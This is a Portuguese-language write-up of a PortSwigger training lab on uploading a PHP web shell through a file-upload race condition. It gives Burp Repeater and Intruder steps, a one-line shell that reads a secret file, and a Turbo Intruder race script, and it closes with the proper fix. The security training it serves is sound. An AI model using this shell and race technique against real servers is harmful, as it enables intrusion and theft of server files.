# Lab 07 — Web Shell Upload via Race Condition

**Nível:** Expert  
**URL:** https://portswigger.net/web-security/file-upload/lab-file-upload-web-shell-upload-via-race-condition  
**Categoria:** File Upload

## Objetivo

Explorar a janela de tempo entre o servidor salvar o arquivo temporariamente e o servidor validá-lo e excluí-lo, acessando o web shell PHP durante esse intervalo para ler `/home/carlos/secret`.

## Vulnerabilidade

O servidor processa uploads em duas etapas sequenciais: primeiro salva o arquivo no diretório de upload, depois valida e exclui se inválido. Entre essas duas etapas existe uma janela de milissegundos onde o arquivo está acessível via web, mesmo que seja rejeitado logo depois.

## Passos para resolver

**Conceito de Race Condition:**

```
[Upload envia shell.php]
        ↓
[Servidor salva TEMPORARIAMENTE em /files/avatars/shell.php]   ← JANELA DE EXPLORAÇÃO
        ↓
[Validação detecta que não é imagem → EXCLUI o arquivo]
```

**Método 1 — Burp Repeater em paralelo:**

1. Faça login com `wiener:peter`
2. Crie `shell.php` com o payload abaixo
3. Intercepte o upload no Burp Repeater (aba R1)
4. Crie uma segunda aba no Repeater (R2) com a requisição GET do arquivo
5. No Burp Repeater, selecione ambas as abas → botão direito → "Send group in parallel"
6. Repita várias vezes até capturar a resposta com o segredo na aba R2

**Método 2 — Burp Intruder com null payloads:**

1. Configure o upload de `shell.php` no Intruder
2. Tipo de ataque: Sniper com posição vazia
3. Payload: Null payloads, repetir continuamente
4. Em paralelo no Repeater, envie o GET para o arquivo repetidamente
5. Quando o Repeater retornar o conteúdo PHP executado → capture o segredo

**Método 3 — Turbo Intruder (mais eficiente):**

## Payload / Arquivo malicioso

Conteúdo do `shell.php`:

```php
<?php echo file_get_contents('/home/carlos/secret'); ?>
```

Requisição GET na aba R2 do Repeater:

```
GET /files/avatars/shell.php HTTP/1.1
Host: <LAB-ID>.web-security-academy.net
```

Script para Turbo Intruder:

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint, concurrentConnections=10)
    
    # Upload do shell
    engine.queue(target.req, gate='race1')
    
    # Múltiplas requisições de acesso paralelas
    for i in range(5):
        engine.queue('''GET /files/avatars/shell.php HTTP/1.1\r\nHost: TARGET\r\n\r\n''', gate='race1')
    
    engine.openGate('race1')

def handleResponse(req, interesting):
    if 'carlos' in req.response:
        table.add(req)
```

## Por que funciona

O processamento assíncrono em dois passos cria uma condição de corrida: durante a janela entre salvar e excluir (tipicamente 1 a 100 milissegundos), o arquivo PHP existe no servidor e é acessível via HTTP. Ao enviar o upload e o GET simultaneamente (em paralelo), aumenta-se a probabilidade de acertar essa janela. A solução correta seria validar o arquivo antes de salvá-lo, ou usar um diretório temporário inacessível via web durante a validação.
